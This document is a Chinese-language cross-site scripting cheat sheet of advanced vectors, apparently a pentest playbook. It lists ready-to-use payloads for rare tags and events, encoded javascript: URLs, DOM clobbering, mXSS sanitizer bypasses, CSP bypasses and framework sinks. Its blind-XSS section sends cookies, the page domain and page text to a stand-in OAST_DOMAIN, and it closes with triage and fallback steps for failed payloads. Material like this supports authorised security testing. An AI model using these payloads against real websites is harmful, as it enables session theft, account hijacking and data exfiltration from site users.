# 高级向量

## 少见标签与事件

```html
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<svg><set onbegin=alert(1) attributeName=x>
<details open ontoggle=alert(1)>
<input autofocus onfocus=alert(1)>
<video><source onerror=alert(1)>
<audio src=x onerror=alert(1)>
<body onpageshow=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<object data="javascript:alert(1)">
<embed src="javascript:alert(1)">
```

事件名替换：`onpointerover` `onanimationstart` `ontransitionend` `onbeforetoggle` `oncontentvisibilityautostatechange`。

## 协议与编码

```text
javascript:alert(1)
java\tscript:alert(1)
java\nscript:alert(1)
javascript&#58;alert(1)
&#x6a;avascript:alert(1)
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
<svg/onload=alert(1)>
```

属性内无引号：` onmouseover=alert(1) x=`。

## DOM 型

source：`location.hash/search`、`window.name`、`document.referrer`、`postMessage`、`localStorage`、`history.state`。

sink：`innerHTML`、`outerHTML`、`insertAdjacentHTML`、`document.write`、`eval`、`Function`、`setTimeout(string)`、`Range.createContextualFragment`、`jQuery.html/append`、`srcdoc`、`href/src/style`。

## DOM Clobbering

```html
<form id=config><input name=action value=javascript:alert(1)>
<img name=x src=x onerror=alert(1)>
<a id=x href=javascript:alert(1)>
```

让脚本读到的全局变量变成攻击者控制的元素；常用于绕过依赖 DOM 配置的脚本。

## sanitizer / mXSS

```html
<svg><style><img src=x onerror=alert(1)>
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>
<math><mtext></mtext><style><img src=x onerror=alert(1)>
```

先抓 DOMPurify 版本（`dompurify.min.js` 路径 / source map），再按版本公告试；二次渲染（先存实体，再 `innerHTML` 解码）是常见入口。

## CSP 绕过

| 条件 | 手法 |
| --- | --- |
| `script-src 'self'` + JSONP | `<script src=/jsonp?callback=alert(1)>` |
| CDN 白名单 | CDN 上可控内容 + AngularJS `ng-app` 表达式 |
| `base-uri` 未限制 | `<base href=//OAST_DOMAIN/>` |
| `unsafe-eval` | `eval` / `Function` |
| `strict-dynamic` | 找已信任脚本的 gadget |
| nonce 可预测/可注入 | 用 nonce 重放 |

Angular 表达式：`{{constructor.constructor('alert(1)')()}}`（旧版 sandbox 绕过）。

## 框架 sink

| 框架 | sink |
| --- | --- |
| React | `dangerouslySetInnerHTML`、`href={userInput}` |
| Angular | `bypassSecurityTrustHtml`、模板表达式 |
| Vue | `v-html`、`v-bind:href` |
| Svelte | `{@html}` |
| Next.js | `dangerouslySetInnerHTML`、`__NEXT_DATA__` |
| jQuery | `.html()`、`.append()`、`$.globalEval` |

## 盲 XSS

```html
<script src=//OAST_DOMAIN/x.js></script>
<img src=x onerror="fetch('//OAST_DOMAIN/'+document.domain)">
<script>new Image().src='//OAST_DOMAIN/?c='+document.cookie</script>
<script>navigator.sendBeacon('//OAST_DOMAIN/',document.body.innerText)</script>
```

入口：反馈、工单、客服备注、UA、Referer、文件名、导入的 CSV/日志。

## 判定

- `hit`：载荷落入可执行上下文 **且浏览器执行**（无头浏览器截图/控制台）；curl 回显不算
- 存储型：写入 → 退出 → 换账号/无痕 → 仍执行
- 假点：实体编码、CSP 拦截、sanitizer 改写 —— 记录改写后的形态

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 全编码 | 找未覆盖的属性/JS 上下文或 DOM 型 |
| CSP 拦 | 找白名单/CDN/base-uri/JSONP |
| sanitizer 改写 | 记规则，试 mXSS/命名空间/二次渲染 |
| 只影响自己 | self-XSS，降级 |
